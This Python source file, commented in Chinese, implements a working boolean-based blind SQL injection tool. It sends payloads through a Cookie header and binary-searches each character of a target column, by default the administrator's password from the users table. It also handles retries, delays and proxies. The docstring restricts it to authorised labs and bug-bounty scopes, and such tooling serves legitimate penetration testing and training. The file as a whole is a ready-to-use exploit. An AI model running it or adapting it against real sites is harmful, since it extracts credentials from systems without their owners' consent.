# -*- coding: utf-8 -*-
"""Cookie 型布尔盲注引擎：二分法逐字符提取目标字段。

仅限明确授权的靶场、SRC 范围与自建环境使用。

当前版本注入点固定在 **Cookie**（payload 通过 Cookie 头发送），
URL 参数与请求头注入不在支持范围内。

三个核心函数（``ask`` / ``get_length`` / ``get_char``）的二分逻辑由使用者实现，
参数化、异常重试与请求间隔在本类外层完成。
"""

import functools
import time

import requests


class BlindInjector:
    """一次盲注任务的执行器，一个实例对应一次提取。"""

    INJECT_MARK = "{payload}"

    def __init__(
        self,
        url: str,
        cookie_template: str,
        success_flag: str = "Welcome back",
        table: str = "users",
        column: str = "password",
        where_clause: str = "username='administrator'",
        quote: str = "'",
        comment: str = "--;",
        max_length: int = 80,
        char_min: int = 32,
        char_max: int = 126,
        delay: float = 0.0,
        timeout: float = 10.0,
        retries: int = 2,
        proxy: str = "",
        verbose: bool = False,
    ) -> None:
        self.url = url
        self.cookie_template = cookie_template or ""
        self.success_flag = success_flag
        self.table = table
        self.column = column
        self.where_clause = where_clause
        self.quote = quote if quote is not None else "'"
        self.comment = comment if comment is not None else "--;"
        self.max_length = max_length
        self.char_min = char_min
        self.char_max = char_max
        self.delay = delay
        self.timeout = timeout
        self.retries = retries
        self.proxy = proxy
        self.verbose = verbose

        self.session = requests.Session()
        self.session.headers["User-Agent"] = "RuaSecBox/0.1 (+authorized-testing)"
        if proxy:
            self.session.proxies.update({"http": proxy, "https": proxy})
        else:
            self.session.trust_env = False

        self.requests_sent = 0
        self.errors = 0
        self._stop = False

        if self.INJECT_MARK not in self.cookie_template:
            raise ValueError(
                f"Cookie 模板里没有找到注入占位符 {self.INJECT_MARK}"
            )

        # 把重试与请求间隔包在 ask 外面，ask 本身的逻辑不动
        self.ask = self._retry_guard(self.ask)

    # ---------------- 外围：重试 / 间隔 / 取消 ----------------
    def _retry_guard(self, fn):
        @functools.wraps(fn)
        def wrapper(*args, **kwargs):
            last_error = None
            for attempt in range(self.retries + 1):
                if self._stop:
                    raise RuntimeError("任务已被取消")
                try:
                    if self.delay:
                        time.sleep(self.delay)
                    self.requests_sent += 1
                    return fn(*args, **kwargs)
                except requests.RequestException as exc:
                    last_error = exc
                    self.errors += 1
                    if attempt < self.retries:
                        time.sleep(0.8 * (attempt + 1))
            raise RuntimeError(f"请求连续失败 {self.retries + 1} 次：{last_error}")

        return wrapper

    def stop(self) -> None:
        self._stop = True

    # ---------------- 核心：二分逻辑 ----------------
    def ask(self, condition):
        payload = f"{self.quote} AND ({condition}){self.comment}"
        cookie = self.cookie_template.replace(self.INJECT_MARK, payload)
        if not cookie:
            raise RuntimeError("Cookie 模板为空")
        r = self.session.get(self.url, headers={"Cookie": cookie}, timeout=self.timeout)
        if self.verbose:
            print(payload)
            print(r.status_code, len(r.text))
        return self.success_flag in r.text

    def get_length(self):
        low, high = 1, self.max_length
        while low < high:
            mid = (low + high) // 2
            condition = f"(SELECT LENGTH({self.column}) FROM {self.table} WHERE {self.where_clause})>{mid}"
            if self.ask(condition):
                low = mid + 1
            else:
                high = mid
        return low

    def get_char(self, pos):
        low, high = self.char_min, self.char_max
        while low < high:
            mid = (low + high) // 2
            condition = f"(SELECT ASCII(SUBSTRING({self.column},{pos},1)) FROM {self.table} WHERE {self.where_clause})>{mid}"
            if self.ask(condition):
                low = mid + 1
            else:
                high = mid
        return chr(low)

    # ---------------- 编排 ----------------
    def run(self, on_progress=None):
        """执行一次完整提取。

        ``on_progress`` 可选，签名为 ``fn(stage, payload_dict)``：
        - ``("length", {"length": n})``
        - ``("char", {"pos": i, "char": c, "password": "..."})``
        - ``("done", {"password": "...", "requests": n, "errors": n})``
        """
        self.requests_sent = 0
        self.errors = 0

        length = self.get_length()
        if on_progress:
            on_progress("length", {"length": length})

        password = ""
        for pos in range(1, length + 1):
            if self._stop:
                raise RuntimeError("任务已被取消")
            char = self.get_char(pos)
            password += char
            if on_progress:
                on_progress("char", {"pos": pos, "char": char, "password": password})

        summary = {
            "password": password,
            "length": length,
            "requests": self.requests_sent,
            "errors": self.errors,
        }
        if on_progress:
            on_progress("done", summary)
        return summary
